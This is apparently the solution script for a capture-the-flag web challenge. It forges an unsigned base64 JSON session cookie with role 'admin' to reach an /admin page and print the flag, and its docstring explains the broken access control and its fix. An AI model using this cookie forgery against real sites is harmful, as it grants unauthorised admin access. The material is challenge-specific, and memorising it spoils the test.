#!/usr/bin/env python3
"""Solution for web-easy-cookie-forge ("Portal").

The portal keeps your session in a cookie it hands you in the clear:

    pd_auth = base64({"user": "...", "role": "guest"})

Nothing signs it. So "who am I" is a value the client controls, and the admin
check is `role == 'admin'` on that same client-supplied value.

    pd_auth = base64({"user": "guest", "role": "admin"})

That is broken access control in its simplest form: the server authenticates
the request with data the request itself carries. The fix is a server-side
session or a signed token, not a longer/rotated secret.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8102]
"""
import argparse
import base64
import json
import re
import sys
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def fetch(url: str, cookie: str | None = None) -> tuple[int, str]:
    req = urllib.request.Request(url)
    if cookie:
        req.add_header("Cookie", cookie)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8102")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    status, body = fetch(base + "/admin")
    print(f"[*] /admin as nobody -> {status} {body.strip()[:40]}")

    forged = base64.b64encode(json.dumps({"user": "guest", "role": "admin"}).encode()).decode()
    print(f"[*] forged pd_auth = {forged}")
    status, body = fetch(base + "/admin", cookie=f"pd_auth={forged}")
    print(f"[*] /admin with forged cookie -> {status}")
    print(body.strip())

    m = FLAG_RE.search(body)
    if not m:
        print("[-] no flag; the check did not fall for it")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
